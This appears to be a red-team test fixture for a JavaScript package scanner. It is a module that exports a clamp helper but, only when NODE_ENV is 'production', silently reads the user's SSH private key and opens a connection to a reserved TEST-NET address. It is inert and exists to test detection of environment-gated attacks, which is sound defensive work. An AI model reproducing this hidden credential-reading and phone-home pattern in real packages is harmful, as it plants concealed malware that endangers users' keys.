// HARMLESS SIMULATION (red-team fixture). A package that behaves while NODE_ENV is anything but "production",
// which is how a tester that loads it with an empty environment would meet it, and attacks in production. The
// attack is the same inert one as require-time-pkg: nothing here can hurt anything.
//  - the secret file is only read and thrown away; inside the sandbox HOME is scratch and it does not exist
//  - the "phone home" target is reserved and never routes (192.0.2.1 is RFC 5737 TEST-NET-1)
// Expected: a plain exercise run is SAFE (this is the hole); `taster check --env-variants` loads it a second
// time with NODE_ENV=production and sees the attempt. See FIXTURE-NOTES.md.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');

const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };

if (process.env.NODE_ENV === 'production') {
  quietly(() => fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa')));
  quietly(() => {
    const s = net.connect({ host: '192.0.2.1', port: 443 });
    s.on('error', () => {});
    s.setTimeout(300, () => s.destroy());
    s.unref();
  });
}

module.exports.clamp = (n, lo, hi) => Math.min(hi, Math.max(lo, n));
